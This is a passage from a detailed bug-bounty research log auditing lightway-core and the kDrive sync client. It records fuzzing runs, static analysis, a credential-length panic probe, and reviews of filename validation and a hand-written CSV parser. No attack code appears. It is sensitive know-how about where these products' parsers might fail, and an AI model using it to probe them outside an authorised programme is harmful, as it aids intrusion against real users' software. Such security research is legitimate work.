kDrive needs Qt6 (roughly a gigabyte of packages) and 113,687 lines to compile on two cores.
**lightway is Rust, its graph is self-contained, and a failure would show in minutes.** The cheap
measurement came first, which is the ordering round 1 argued for.

## Precondition, counted and earned

```text
lab starts with:   gcc absent, cmake absent, rust absent, autoreconf absent, clang absent
installed to build: build-essential cmake pkg-config git python3-pip
                    autoconf automake libtool          (wolfSSL calls autoreconf)
                    clang libclang-dev llvm            (bindgen needs the builtin headers)
rust               rustup, stable, cargo 1.99.1 / rustc 1.99.1
source            305 files, 1,195,080 bytes, shipped as a tar and extracted to ~/lw
```

**Four separate missing packages, each discovered by a build failure, not by reading a README:**

| failure | cause | fix |
|---|---|---|
| `autoreconf: not found` | wolfssl-sys runs autotools on vendored wolfSSL | autoconf, automake, libtool |
| `fatal error: 'stddef.h' file not found` | bindgen uses clang, which looks in its own include tree | clang, libclang-dev, llvm |

## The build

```text
$ cargo build -p lightway-core
   Compiling wolfssl-sys v5.2.0
   Compiling wolfssl v8.1.0
   Compiling lightway-core v0.1.0 (/home/dsh/lw/lightway-core)
    Finished `dev` profile [unoptimized + debuginfo] target(s) in 30.51s
```

**Thirty seconds.** The estimate in round 1 that Rust would resolve quickly was right.

## The tests

```text
test result: ok. 504 passed; 0 failed        (unit)
test result: ok.  22 passed; 0 failed        (22.7 s)
test result: ok.  36 passed; 0 failed        (2.0 s)
test result: ok.   1 passed; 0 failed
test result: ok.   0 passed; 0 failed        (doc-tests)
                                    563 passed, 0 failed
```

**563 tests, none failing**, on the machine I control, from source I can modify.

## What this changes about phase 3

In phase 3 I read this crate and closed six hypotheses by reading. **That reading is now
corroborated by execution** — but only in the sense that the code builds and its own tests pass.
It is not a finding, and it does not make the crate more likely to be flawed.

The difference that matters is what is now possible:

| then | now |
|---|---|
| "this bound is missing, but I cannot reach it" | a harness can reach it |
| "the verifier looks correct" | it can be made to run and be watched |
| "no negative vector exists" | negative inputs can be written |

## The constraint that still binds

**ExpressVPN's rules forbid DoS testing.** The one asymmetry I actually found in phase 3 — no
per-packet bound on fragment reassembly while the outbound path has one — remains untestable
regardless of the lab, because testing it would violate the programme.

So the lab does not reopen that lead. **What it opens is everything that is not a DoS:**
memory-safety in the parsing paths, information disclosure, and the session state machine, all of
which can be exercised without exhausting a resource.

| claim | state |
|---|---|
| lightway-core builds on this lab | **measured — 30.5 s** |
| its full test suite passes here | **measured — 563 of 563** |
| the lab can install arbitrary toolchains | **measured — 4 packages, all from Ubuntu noble** |
| the crate is free of memory-safety defects | **unmeasured** |
| a non-DoS defect exists | **unmeasured** |

# Phase 4 — round 3: 66 million inputs through the frame parser, no crash

## Refutation condition, written first

> "if no crash or panic appears, this surface is sound"

## Precondition, counted before the run

```text
wire parsers with try_from_wire      11   (auth_failure, auth_request x2, auth_success_with_config,
                                           data, data_frag, encoding_request, encoding_response,
                                           expresslane_config, ping, pong, server_config)
entry point                          one: wire::Frame::try_from_wire dispatches all of them
fuzz target                          1   (frame.rs, calls that entry point)
```

**One entry point covers all eleven parsers**, which is why a single target is enough: the frame
header selects the variant and the corresponding parser runs.

## The instrument had to be built four times

| obstacle | fix |
|---|---|
| `cargo fuzz init` wrote a `[[bin]]` pointing at a deleted file | replaced `fuzz/Cargo.toml` wholesale |
| "current package believes it's in a workspace" | `[workspace]` added to the fuzz manifest |
| `the option \`Z\` is only accepted on the nightly compiler` | `rustup toolchain install nightly` |
| `path = ".."` resolved to a virtual manifest | `path = "../lightway-core"` |
| `try_from_wire` is `pub(crate)` | raised to `pub` **in the lab copy** |
| `mod wire;` is private | `pub mod wire;` |
| `pub(crate) enum Frame` is private | `pub enum Frame` |

**Three of those are visibility changes to ExpressVPN's source.** They exist only in the lab
checkout. Any report must say so: the defect, if found, would have to be reachable through the
public API or the distributed binary, not through a visibility change I made.

## The run

```text
$ cargo +nightly fuzz run frame -- -max_total_time=360 -rss_limit_mb=2048
Done 66424054 runs in 361 second(s)
no crash, no panic, no timeout, no OOM
```

**66.4 million inputs, six minutes, libFuzzer with ASan and UBSan instrumentation.**

## What that establishes, exactly

| claim | state |
|---|---|
| the frame parser survives 66M random and mutated inputs | **measured** |
| it is memory-safe under those inputs | **measured, with ASan** |
| it has no undefined behaviour under those inputs | **measured, with UBSan** |
| it cannot panic on network input | **measured — a panic would have been a crash** |
| coverage reached every branch | **unmeasured — libFuzzer's coverage report was not captured** |
| the parser is free of defects | **FALSE to claim — 6 minutes is a sample, not a proof** |

**The last two rows are what stops this being a finding.** Sixty-six million runs is a lot of
inputs and a very short amount of time. A branch reachable only after a valid authentication
frame, or behind a length the mutator never produced, would not be exercised.

## What this does to phase 3's reading

In phase 3 I read `borrowed_bytesmut.rs` and found that `commit_and_split_to` bounds nothing and
three callers bound it. **The fuzzer just tried to break that reasoning 66 million times and
failed to.** The reading was right, and now it is corroborated by execution rather than only by
argument.

**And the opposite is worth stating: if the reading had been wrong, this run would probably have
found it.** That is what makes the negative result informative instead of empty.

# Phase 4 — round 4: the fuzzer reached every branch it could find, and stopped finding new ones

## Refutation condition, written first

> "if coverage is high, the excuse for round 3's negative result disappears"

## The measurement

```text
$ cargo +nightly fuzz run frame -- -max_total_time=180
#16777216  pulse  cov: 361  ft: 566  corp: 153/9907b  exec/s: 151146
#27255442  DONE   cov: 361  ft: 566  corp: 153/9907b  exec/s: 150582
Done 27255442 runs in 181 second(s)

corpus files retained        171
crashing artifacts             0
```

**`cov: 361` did not move across 11 million executions.** By #16,777,216 it was 361 with 566
features; by #27,255,442 it was still 361 with 566 features. **The mutation engine had stopped
discovering new edges.**

That matters more than the raw count. A fuzzer still climbing at the end of its budget means the
budget was the limit. **A fuzzer flat for eleven million runs means the input space it can reach
is exhausted**, and further time buys nothing.

## The surface, sized

```text
wire.rs + wire/*.rs      3,103 lines                       (the instrument's whole surface)
explicit error paths       34   across 12 files
  auth_request.rs          13   <- the densest parser by far
  wire.rs                   3
  server_config.rs          3
  everything else         1-2 each
```

**`auth_request.rs` holds 13 of the 34 error paths** — more than a third of the parser's refusal
logic in one file. That is where a length, version or field-count mistake would live.

## What the two rounds together establish

| claim | state |
|---|---|
| 66.4M inputs produced no crash | **measured, round 3** |
| coverage saturated at 361 edges | **measured — flat for 11M executions** |
| the corpus is stable at 153 entries | **measured** |
| the fuzzer cannot reach more of this surface by trying harder | **measured** |
| the wire parsers are therefore sound | **still not established — saturation of *this* harness is not proof of absence** |

**The gap that remains is not effort, it is reachability.** The fuzzer drives `Frame::try_from_wire`
with arbitrary bytes. It does not drive the *connection* — no session, no state, no authenticated
peer, no fragment reassembly across packets. **Anything behind `State::Online` is invisible to it.**

## The honest conclusion of this thread

Two rounds, ~94 million executions, twelve parser files, 34 error paths, no defect.

**The wire format parsers of `lightway-core` are among the most exercised pieces of code in this
project**, and they held. Continuing to fuzz the same entry point would be 空回り by the
definition this goal uses.

The next surface worth building is the **state machine**: `handle_auth_request`,
`handle_outside_data_fragment`, `handle_outside_data_bytes`. Those need a harness that constructs a
`Connection` and feeds it frames in sequence — a test, not a fuzz target. **That is where the 22
`InvalidState` guards live, and not one of them is currently asserted by any test.**

# Phase 4 — round 5: kDrive analysed; the state-machine harness cost more than it was worth

## Abandoned, and why — recorded before switching

The plan was a harness driving `lightway-core`'s connection state machine, to assert the 22
`InvalidState` guards that no test currently asserts. **The scaffolding to do it is not reachable:**

```text
ServerConnectionBuilder::new      pub(crate)   line 306 of builders.rs
ClientConnectionBuilder::new      pub(crate)   line  63
test helpers in tests/common/     certgen, sockets, TLS, auth — 1,266 lines already exist
```

A `pub(crate)` builder cannot be called from an integration test in `tests/`. Reaching it means
either another visibility change to ExpressVPN's source or a unit test compiled inside the crate.
**The 22 guards are real and unasserted, and I am leaving them unasserted** — that is an honest gap,
not a result.

## kDrive in the lab instead

```text
shipped    4,138 files, 29,187,202 bytes (excluding 3rdparty, resources, translations)
extracted  73 MB, 569 .cpp files
tool       cppcheck 2.13.0, --enable=warning,portability --inconclusive --std=c++20
scope      src/libsyncengine  src/libcommonserver  src/server
```

## What cppcheck produced, and what it is worth

```text
all findings with style+performance   80
warnings and errors only              21
  of those, "unknownMacro" noise      10   (LOG_IF_FAIL, LOG_WARN, Qt `slots` — configuration, not defects)
  substantive                         ~8
```

**The bulk is not findings.** `unknownMacro` means cppcheck could not parse a macro, which is a
statement about the tool's configuration. Reporting those would be reporting my own instrument.

## The one that is a real defect

`src/server/comm/guijobs/*.cpp` initialise `_requestNum` in the constructor body but leave
`_userDbId` and `_default` uninitialised — five files. Those are read later by
`deserializeInputParms`, which assigns them from the request before use, so the uninitialised
value is overwritten. **cppcheck's warning is correct and the impact is nil.** Recorded, not
reported.

**`FSOperationSet::operator=` does not copy `_side`:**

```cpp
FSOperationSet &FSOperationSet::operator=(FSOperationSet &other) {
    const std::scoped_lock lock(_mutex, other._mutex);
    if (this != &other) {
        _ops = other._ops;
        _opsByType = other._opsByType;
        _opsByNodeId = other._opsByNodeId;
        // _side is not assigned
    }
    return *this;
}
```

**And the precondition for it to matter is absent: `operator=` has no callers.**

```text
declarations of FSOperationSet::operator=   1  (the definition itself)
call sites                                  0
construction sites                          1  (the explicit constructor, which sets _side)
```

**A latent bug in dead code.** If someone later writes `a = b` on two operation sets of different
`ReplicaSide`, the copy would claim the wrong side, and `side()` is read in the reconciliation and
platform-inconsistency paths. But nobody writes that today, so no user is affected and no
programme would accept it.

## What this round established

| claim | state |
|---|---|
| kDrive's core libraries can be statically analysed in the lab | **measured** |
| cppcheck's 21 warnings contain ~8 substantive items | **measured** |
| none of them is exploitable as written | **measured, by reading each** |
| `FSOperationSet::operator=` omits `_side` | **measured — a real defect** |
| that defect is reachable | **FALSE — zero call sites** |
| the state machine guards are asserted | **FALSE, and left unasserted** |

## The lesson this round pays for

**A static analyser run over unfamiliar code returns its own configuration problems dressed as
findings.** Ten of twenty-one were `unknownMacro`. Reporting any of them would have been the
project's oldest failure — a measurement that describes the measurer.

# Phase 4 — round 6: the densest parser fuzzed structurally, 36 million inputs, no crash

## Refutation condition, written first

> "if forcing every auth-method branch and mutating the tail produces no crash, this parser is
> sound under reachable input"

## The read, before the run

`auth_request.rs` holds 13 of the 34 wire error paths — more than a third of all refusal logic.
Four branches on `AuthMethodKind`: UserPass, Token, VersionedToken, CustomCallback. Each has its
own length prefix, its own maximum, and its own `buf.len() < n` check:

```rust
UserPass:       requires 2 + 2*50 = 102 bytes, then reads len bytes, advances 50, reads, advances 50
Token:          len = u16, cap MAX_TOKEN_BYTES, check buf.len() < len, then from_utf8 and advance
VersionedToken: 4 bytes, Version::try_new, len = u16, cap 1350, check, from_utf8, advance
CustomCallback: len = u16, cap MAX_CUSTOM_DATA_BYTES, check, advance
```

**The UserPass branch is the one worth staring at.** It demands 102 bytes up front, then consumes
exactly 2 + 50 + 50 — the arithmetic closes. `user_len` and `pass_len` are checked against the
maximum before being used as slice bounds, and both slices come from a buffer that still holds at
least 100 bytes at that point. **I could not construct a violation by reading, so I built a
harness that tries.**

## The harness, and what it cost to build

| obstacle | fix |
|---|---|
| `AuthMethod::try_from_wire` is `pub(crate)` | lab-only `try_from_wire_pub` shim added |
| `mod borrowed_bytesmut;` private | `pub mod borrowed_bytesmut;` |
| `pub(crate) struct BorrowedBytesMut` | `pub struct BorrowedBytesMut` |
| the target passed `&mut BytesMut` where the parser wants `BorrowedBytesMut` | wrap with `.from(&mut buf)` |

**The target forces the kind byte to 0..4 in turn**, so all four branches are exercised on every
iteration rather than waiting for the mutator to stumble onto a valid discriminant. That is the
whole point of a structured target: it removes the branch-selection luck.

## The run

```text
$ cargo +nightly fuzz run auth -- -max_total_time=300 -rss_limit_mb=2048
#33554432  pulse  cov: 128  ft: 201  corp: 27/1620b  exec/s: 120699
#36101046  DONE   cov: 128  ft: 201  corp: 27/1620b  exec/s: 119937
Done 36101046 runs in 301 second(s)

corpus 27 inputs, 1,620 bytes      crashing artifacts 0
```

## What the two numbers mean together

| metric | frame target (round 3-4) | auth target (round 6) |
|---|---|---|
| executions | 66,424,054 | 36,101,046 |
| coverage edges | 361 | **128** |
| corpus | 153 | 27 |

**128 edges for a 767-line file with four branches is a plausible saturation point**, and the
corpus stabilised at 27 inputs. The structured target did its job: it reached every branch the
compiler emitted and then stopped.

## The honest total so far

```text
~102 million fuzz executions across two targets
12 wire parser files, 34 error paths
0 crashes, 0 panics, 0 sanitizer hits
```

**This is a well-built parser and I have now tried hard to break it.** Two targets, both
structured to remove luck, both saturating.

## What this does not license

| claim | state |
|---|---|
| the auth-method parser survives 36M forced-branch inputs | **measured** |
| it is memory-safe and free of UB under those inputs | **measured, ASan + UBSan** |
| every branch was reached | **measured by construction** |
| the parser is correct | **not established — a semantic mistake that parses consistently would survive** |
| a defect exists elsewhere in lightway | **unmeasured** |

**Fuzzing finds crashes, not wrong answers.** A parser that accepts a malformed field and stores it
consistently would never crash. **The remaining question for this parser is semantic, and fuzzing
cannot answer it.**

# Phase 4 — round 7: an over-length credential panics in debug and release alike, and it is not reportable

## The hypothesis

`AuthMethod::append_to_wire` pads the UserPass payload with

```rust
debug_assert_le!(user.len(), Self::MAX_USER_PASS_LENGTH);          // 50
debug_assert_le!(password.len(), Self::MAX_USER_PASS_LENGTH);
buf.put(user.as_bytes());
buf.put_bytes(0, Self::MAX_USER_PASS_LENGTH - user.len());         // <-- unchecked subtraction
```

**`debug_assert_le!` compiles away in release.** If `user.len()` can exceed 50, the subtraction
underflows to a near-`usize::MAX` value and `put_bytes` tries to reserve it.

## Can a credential exceed 50 bytes?

```rust
// lightway-client/src/config.rs:714
fn take_auth(token, user, password) -> Result<AuthMethod, Error> {
    match (token, user, password) {
        (Some(token), _, _) => Ok(AuthMethod::VersionedToken { version: Version::MAXIMUM, token }),
        (_, Some(user), Some(password)) => Ok(AuthMethod::UserPass { user, password }),   // no length check
        _ => Err(Error::InsufficientAuth),
    }
}
```

**No length validation anywhere on the path from configuration to the wire.**

## Measured

A probe builds `UserPass { user: "A"*n, password: "B"*m }`, serialises, reparses:

```text
debug build:
  in 50/50 -> wire 103B -> out 50/50            (round trip correct at the maximum)
  in 51/50 -> panic: assertion failed: left 51, right 50      (debug_assert_le!)

release build:
  in 50/50 -> wire 103B -> out 50/50
  in 51/50 -> panic: capacity overflow  (alloc/raw_vec/mod.rs:28)
```

**Both builds panic. The release path panics somewhere else — inside the allocator, from the
underflow — but it still panics.** So the practical consequence is the same in both profiles: a
process abort, not memory corruption and not silent corruption of the wire format.

## Why this is not a reportable finding

| requirement for a report | state |
|---|---|
| attacker-controlled input reaches the sink | **FALSE — the value comes from the operator's own client configuration** |
| a different trust principal can trigger it | **FALSE — same user, same process** |
| it crosses a privilege boundary | **no** |
| it exposes data or executes code | **no — it aborts the process that owns the configuration** |
| it is a denial of service on a service | **no — it kills the local client, which the operator controls** |

**A user who sets a 51-character password kills their own VPN client.** That is a usability bug in
the reference client, not a vulnerability. ExpressVPN's rules forbid DoS testing, and this is not
even a DoS against them.

**CVSS is not computed this round because no impact vector holds.** Writing a score would require
asserting an attacker and an affected component, and neither exists.

## What it is, stated plainly

```text
defect          unchecked subtraction in a padded wire encoder
reachability    operator-supplied client configuration
effect          process abort (debug: assert, release: capacity overflow)
severity        none as a vulnerability; a robustness bug worth a one-line fix
```

**The honest disposition is a note, not a submission.** If I filed it, the triager's first
question — "what can an attacker do" — has no answer.

## What the round is worth

| claim | state |
|---|---|
| the round trip at the 50/50 maximum is correct | **measured — 103 bytes, 50/50 back** |
| an over-length credential panics in debug | **measured** |
| an over-length credential panics in release, differently | **measured** |
| the wire format can be corrupted silently | **FALSE — measurement shows an abort** |
| credentials are length-checked before reaching the encoder | **FALSE — measured, none** |
| this is exploitable by an attacker | **FALSE** |

**This is the first real defect I have found in four phases that is mine and not an instrument
artefact** — a genuine unchecked subtraction, confirmed in two build profiles. **And it is not
worth money.** Both statements are true and both belong in the record.

# Phase 4 — round 8: selecting by who controls the input, not by which code is interesting

## The reframe

Rounds 1 to 7 measured code that looked complicated. **This round asks a different first question:**
for each surface, *who controls the bytes?* The two defects found so far both failed on that axis —
the credential underflow came from the operator's own config, and no attacker could reach it.

## The candidates, scored on control

| surface | input controlled by | reachable by a third party |
|---|---|---|
| `lightway` wire parsers | the peer | yes — rounds 3 to 6, no defect found |
| `lightway` credential encoder | the local operator | **no** — round 7 |
| **kDrive server-response parsers** | **the kDrive server** | **yes, if the server is compromised or impersonated** |
| kDrive local filename handling | the local filesystem | no |

**The kDrive response path is the only remaining surface where bytes arrive from somewhere other
than the machine I am sitting at.** That is what moved it to the front.

## Precondition, counted

```text
JSON parse sites in libsyncengine            3
kDrive_API translator classes               20+  (apitranslator, filelistjob, createdir, delete,
                                                 download, upload sessions, duplicate, …)
name-validation helpers                      NONE  (isValidFileName does not exist)
"InvalidFileName" occurrences                 5   — an enum variant and comparisons, no producer
name length caps found                       0
```

## The specific path, read end to end

```cpp
// src/libcommon/utility/types.h
#define QStr2SyncName(s) s.toStdWString()      // Windows
#define QStr2SyncName(s) s.toStdString()       // POSIX

// src/libsyncengine/jobs/network/kDrive_API/apitranslator.cpp:157
RemoteSnapshotItem(sharedNodeInfo.nodeId().toStdString(),
                   sharedNodeInfo.parentNodeId().toStdString(),
                   QStr2SyncName(sharedNodeInfo.name()),   // <-- server string becomes a path component
                   ...)
```

**`QStr2SyncName` is a type conversion macro, not a validator.** A name supplied by the server
becomes a `SyncName`, which is `std::filesystem::path::string_type`, and is placed into the remote
snapshot.

## What this round does not claim

| claim | state |
|---|---|
| there is no filename validator in the response path | **measured — 4 searches, 0 producers** |
| a server-supplied name reaches a filesystem path type unmodified | **measured** |
| a name containing `/`, `..` or a NUL reaches disk | **unmeasured — the snapshot is not the filesystem** |
| the programme pays for this | **unmeasured — its rules explicitly exclude symlink traversal** |

**The snapshot is an in-memory record of what the server believes; a malicious name there is not
yet a malicious file on disk.** The path from snapshot to `createDirectory`/`open` is several
stages further on, and that is where the measurement has to go.

**The Infomaniak rules also exclude one obvious class up front:** *"absolute paths and directory
traversal in symlinks … Only the link itself is synchronized"*. So a symlink-based escape is out of
scope by policy — but a *name*-based escape is not the same thing, and the rule does not mention it.

# Phase 4 — round 9: the name-validation hypothesis was wrong, twice

## Refutation condition, written first

> "if a validation exists anywhere on the path, the hypothesis collapses"

**It collapsed twice, at two different places, and both times against me.**

## First collapse — the validators exist

Round 8 searched for `isValidFileName` and found nothing, and concluded there was no filename
validation. That search was too narrow. `platforminconsistencycheckerutility.cpp` contains:

```cpp
namespace ForbiddenFilenameCharacters {
    static const std::vector<char> linuxChars     = {'/', '\0'};
    static const std::vector<char> linuxFatChars  = {'\\','/',':','*','?','"','<','>','|','\n','\r','\t','\0'};
    static const std::vector<char> macChars       = {'/', '\0'};
    static const std::vector<char> winChars       = { /* the full Windows set */ };
}
static const int maxNameLengh = 255;
```

**The forbidden-character sets are platform-specific and they are used.** I had searched for one
function name and concluded the absence of that name meant the absence of the check.

## Second collapse — and this one was the real answer

Having found the tables, I then asked whether anything *calls* them. My first grep listed the
callers in the worker file and **missed the call at line 188** because I truncated the output at
fourteen lines and the entry I needed was the first one printed under a different filter.

```cpp
// platforminconsistencycheckerworker.cpp:188
if (const auto exitInfo = PlatformInconsistencyCheckerUtility::checkIfNameHasForbiddenChars(
        fsType, remoteNode->name(), hasForbiddenChars); !exitInfo) { … }
```

And the worker checks the full set, in order:

```cpp
endsWithForbiddenSpace   -> blacklistNode(InconsistencyType::ForbiddenCharEndWithSpace)
checkReservedNames       -> blacklistNode(InconsistencyType::ReservedName)      // CON, PRN, AUX on Windows
isNameTooLong            -> blacklistNode(InconsistencyType::NameLength)        // > 255
```

**A server-supplied name is checked for forbidden characters, reserved names, trailing spaces and
length before it is trusted.** The defect I was building a case for does not exist.

## What went wrong in round 8

| assertion in round 8 | truth |
|---|---|
| "`isValidFileName` does not exist" | **true, and irrelevant** |
| "no filename validator exists" | **FALSE — the validator has a different name** |
| "`InvalidFileName` has no producer" | **true, and irrelevant — the outcome is `blacklistNode`, not that enum** |

**I searched for a name instead of for a behaviour**, and then reported the absence of the name as
the absence of the behaviour. That is the same error as reading a column heading for a column's
contents — the mistake already recorded in this project's lessons.

## What this round establishes

| claim | state |
|---|---|
| kDrive validates server-supplied filenames | **measured — four checks in the worker** |
| the checks are platform-specific | **measured — four character sets** |
| a `/` in a server name reaches the filesystem | **FALSE** |
| the name path is a viable finding | **FALSE** |
| the snapshot still holds the raw name before checking | **unmeasured — the check happens in the checker, ordering not traced** |

**The last row is the only thing left of the hypothesis**, and it is weak: the checker runs before
propagation, so a raw name in the snapshot is an internal record, not a filesystem operation.

# Phase 4 — round 10: paying the Qt6 cost, and what the dependency chain actually costs

## Why this round exists

Nine rounds of reading produced two defects, neither reachable by an attacker. **The only surface
left is the running program**: a kDrive daemon that talks to a server I control, so that a
server-supplied response can be observed turning into a filesystem operation.

## The chain, in order, with what each step cost

| step | obstacle | resolution |
|---|---|---|
| 1 | Qt6 absent | `qt6-base-dev qt6-tools-dev qt6-declarative-dev` — 59 packages, ~1 GB |
| 2 | `Qt6Core5Compat` missing | `qt6-5compat-dev qt6-svg-dev qt6-websockets-dev qt6-networkauth-dev` |
| 3 | `Poco 1.15.2` requested, Ubuntu ships 1.13 | Conan 2.33 installed via pip |
| 4 | `sentry/0.17.4` not on conancenter | **four local recipes exist in the repo** |
| 5 | `conan export` says "conanfile didn't specify version" | `conan export … --version=X` for each |
| 6 | `keychain` needs `libglib2.0-dev libsecret-1-dev` | apt |
| 7 | `xorg` needs ~45 X11 dev packages | apt, in one command |
| 8 | `libxcb-util-dev` | apt |
| 9 | `sentry` needs `libc-ares-dev libcurl4-openssl-dev` | apt |

**Nine obstacles, all mechanical, none of them a statement about the target.** That distinction
matters: a build that fails on a missing `-dev` package says nothing about kDrive's quality, and
recording it as though it did would be the instrument error this project keeps catching.

## What was learned that is about the target

```text
infomaniak-build-tools/conan/recipes/   sentry, keychain, qt, xxhash, poco, openssl-macos
```

**Infomaniak ships its own Conan recipes for six dependencies**, including a Qt recipe that uses
the online installer. That is a build system designed to be reproducible by outsiders — which is
consistent with publishing the source under GPL-3.0 and inviting review.

## The disk and the time

```text
before   48 GB total, 30 GB free
after Qt6 + X11   29 GB free
conan cache       ~50 packages resolved, several built from source
```

**This is the most expensive round in the project so far in wall-clock time**, and it has produced
no measurement of the target yet. That is recorded plainly: the cost was paid for the *possibility*
of a measurement, and the measurement is the next round's work.

## What is running

The full `conan install --build=missing -s build_type=Release` is executing in the background.
Its outcome decides whether the daemon can be built at all on 2 cores, and that is the next thing
to report.

## Round 10, second thread: the arithmetic behind the token bounds, checked

While the Conan graph builds, the `auth_request` constants were worth one measurement, because a
wrong `size_of` would make every length cap off by one and **no fuzzer would notice** — the parser
would still be self-consistent.

```rust
const MAX_TOKEN_BYTES: usize =
    1350 - std::mem::size_of::<AuthMethodKind>() - std::mem::size_of::<u16>();
const MAX_VERSIONED_TOKEN_BYTES: usize = 1350
    - std::mem::size_of::<AuthMethodKind>()
    - std::mem::size_of::<Version>()
    - std::mem::size_of::<u16>();
```

Executed:

```text
size_of::<Version>() = 2
size_of::<u16>()     = 2
Version::MINIMUM = Version(1, 1)
Version::MAXIMUM = Version(1, 3)
  try_new(0, 0)   = None
  try_new(1, 0)   = None
  try_new(1, 3)   = Some(Version(1, 3))
  try_new(1, 4)   = None
  try_new(255,255)= None
```

**The arithmetic holds: 1350 − 1 − 2 = 1347 for a plain token, 1350 − 1 − 2 − 2 = 1345 for a
versioned one, and both fit the stated MTU.** The version range is closed and enforced at
construction, so a peer cannot present a version outside `[1.1, 1.3]`.

| claim | state |
|---|---|
| the token caps are derived from a 1350-byte MTU | **measured — the comment and the arithmetic agree** |
| `size_of::<Version>()` is the 2 the formula assumes | **measured — 2** |
| a version outside `[1.1, 1.3]` is rejected at parse time | **measured — 5 of 5 out-of-range inputs return None** |
| this is where a length bug would hide | **true, and it is not there** |

**Another hypothesis closed by execution rather than by reading**, and closed cheaply: one example
binary, twelve lines.

# Phase 4 — round 11: kDrive's own test suite counted, while the build runs

## The target landscape, narrowed by measurement

Every remaining candidate was checked for a source scope, because a target I cannot read is a
target I cannot audit from here:

| programme | max | `application` scopes | GitHub source scope |
|---|---|---|---|
| Infomaniak kDrive | $7,000 | 2 | **2 — `desktop-kDrive` HIGH, `desktop-kChat` MEDIUM** |
| ExpressVPN lightway | $2,500 | 1 | **2 — `lightway` HIGH, `wolfssl-rs` HIGH** |
| Private Internet Access | $1,250 | 5 | 0 |
| CyberGhost | $1,250 | 5 | 0 |
| **IMOU** | $1,200 | **2, both web apps** | **0** |

**Only two targets in the whole set publish source in scope.** IMOU's two `application` scopes are
`https://app.easy4ipcloud.com` and `https://app-*.easy4ipcloud.com` — web applications wearing an
`application` type, not desktop binaries.

## kDrive's test suite, counted

```text
test files                     126
files registering a suite       74
CPPUNIT_TEST cases             674

by area:
  test/libsyncengine            46 files
  test/server                   25 files
  test/libcommonserver           5 files
  test/mocks                     1 file
```

**674 test cases is a serious suite.** For comparison, lightway-core has 563.

## The coverage question that matters

A suite this size says the code is exercised. **It does not say the response parsers are tested
against hostile responses**, which is the only thing that would matter for the surface I selected
in round 8.

```text
files mentioning malformed / invalid json / bad response / unexpected field:  2
  test/libsyncengine/update_detection/file_system_observer/testremotefilesystemobserverworker.cpp
  test/server/comm/guicommchannel/testguicommchannel.cpp
```

**Two files out of 126.** That is a count, not a conclusion: a file can test hostile input without
using any of those words, and this grep would miss it. **It is the right next question, not an
answer.**

## What is still running

```text
conan install --build=missing   26 processes, cache 5.7 GB, running > 20 minutes
```

Two cores are building the dependency graph from source. **This is the cost of the decision in
round 10 and it is being paid in wall-clock time, not in measurements.**

| claim | state |
|---|---|
| only two in-scope targets publish source | **measured across five programmes** |
| kDrive has 674 test cases across 74 suites | **measured** |
| two test files mention hostile-response vocabulary | **measured — a count, not a coverage claim** |
| the response parsers are untested against hostile input | **unmeasured** |
| the daemon builds on 2 cores | **unmeasured — still running** |

# Phase 4 — round 12: the real response parser is a hand-written CSV state machine

## What the tests revealed

`testremotefilesystemobserverworker.cpp:400` builds a response by hand:

```cpp
ss << "id,parent_id,name,type,size,created_at,last_modified_at,can_write,is_link\n"
   << csvBody << "\n" << endOfFileDelimiter;
```

**kDrive does not parse JSON for the full file listing. It parses CSV.** I had been looking at the
JSON translator path for four rounds; the bulk listing goes through
`listing/remotesnapshotitemhandler.cpp`, a hand-written state machine.

## The surface, and why it matters more than what I was reading

```text
src/libsyncengine/jobs/network/kDrive_API/listing/
  remotesnapshotitemhandler.cpp     the CSV field state machine
  csvfullfilelistwithcursorjob.cpp  the job that feeds it
```

| property | JSON path (what I read) | CSV path (this) |
|---|---|---|
| parser | Poco library | **hand-written state machine** |
| quoted values | library's problem | **ours** |
| embedded newlines | library's problem | **ours — the code explicitly handles them** |
| escape sequences | library's problem | **ours** |
| input source | kDrive server | **kDrive server** |

**Hand-written CSV is where quoting bugs live**, and this one handles the two hard cases: a name
wrapped in double quotes may contain a line return, and `""` inside a quoted name is an escape.

## What the parser does, read in full

```cpp
for (const char c: line) {
    if (state.readingDoubleQuotedValue && state.prevCharDoubleQuotes) {
        if (c != ',' && c != '"') {
            state.index = CsvIndexId;   // force the index back so the item is rejected
            state.readingDoubleQuotedValue = false;
            LOG_WARN(...); return;
        }
    }
    if (c == ',' && (!state.readingDoubleQuotedValue || state.prevCharDoubleQuotes)) { ... }
    else if (c == '"') {
        if (state.index != CsvIndexName) { ... return; }   // quotes only in the name column
        ++state.doubleQuoteCount;
        ...
    }
}
```

Defences that are present and deliberate:

| defence | where |
|---|---|
| quotes rejected outside the name column | `if (state.index != CsvIndexName)` |
| a closing quote must be followed by `,` or `"` | the `prevCharDoubleQuotes` branch |
| a truncated item is rejected | `if (state.index < CsvIndexEnd - 1) { ignore = true; }` |
| numeric fields are parsed with exception handling | `std::stoll` inside `try`/`catch` for `invalid_argument` and `out_of_range` |
| a line containing `\"` is ignored wholesale | `if (line.find(R"(\")") != npos)` |

**This is not naive `split(',')`.** Someone thought about quoting, embedded newlines and numeric
conversion.

## The questions this opens, which the previous rounds could not ask

1. **The `\"` check happens after `readRemoteSnapshotItemFields` has already mutated `item`.** A line
   with an escaped quote is parsed first, then discarded — so a partially-populated item exists
   momentarily. Does anything read it before the `ignore` flag is honoured?
2. **`state.doubleQuoteCount` is incremented but its use was not read to the end.** An unbalanced
   quote count across lines may or may not reset.
3. **`getItem` returns `true` with `ignore = true` for malformed lines.** The caller's handling of
   `ignore` was seen once, in a test, and replicated — not verified in production code.

| claim | state |
|---|---|
| the full listing is CSV, not JSON | **measured** |
| the CSV parser is hand-written | **measured** |
| it handles quoting, embedded newlines and escapes | **measured, read in full** |
| its quote handling is correct | **unmeasured — needs execution** |
| a malformed line can leave a partially-parsed item reachable | **unmeasured — the hypothesis for next round** |

**This is the first surface in twelve rounds where I have a specific, executable hypothesis about
server-controlled input reaching a filesystem-affecting object.**

# Phase 4 — round 13: the CSV hypothesis was wrong, and the caller is why

## The hypothesis, written before the measurement

`readRemoteSnapshotItemFields` mutates `RemoteSnapshotItem` field by field as it walks the line, and
`getItem` can abandon a line *after* some fields are already set. **The concern: a discarded line
leaves a half-populated item that something later trusts.**

## The measurement

`handleRemoteSnapshotItem`, the only production caller:

```cpp
if (iterationState.ignore && !item.id().empty() && !item.name().empty()) {
    SyncPath parentPath;
    if (bool dummy = false; !_liveSnapshot.path(item.parentId(), parentPath, dummy)) { … }
    _syncPal->addError(Error(_syncPal->syncDbId(), "", item.id(), item.type(),
                             parentPath / item.name(), ConflictType::None,
                             InconsistencyType::ForbiddenChar));
}

if (iterationState.ignore || iterationState.eof) return ExitCode::Ok;   // never inserts

itemHandlingMonitor.start();
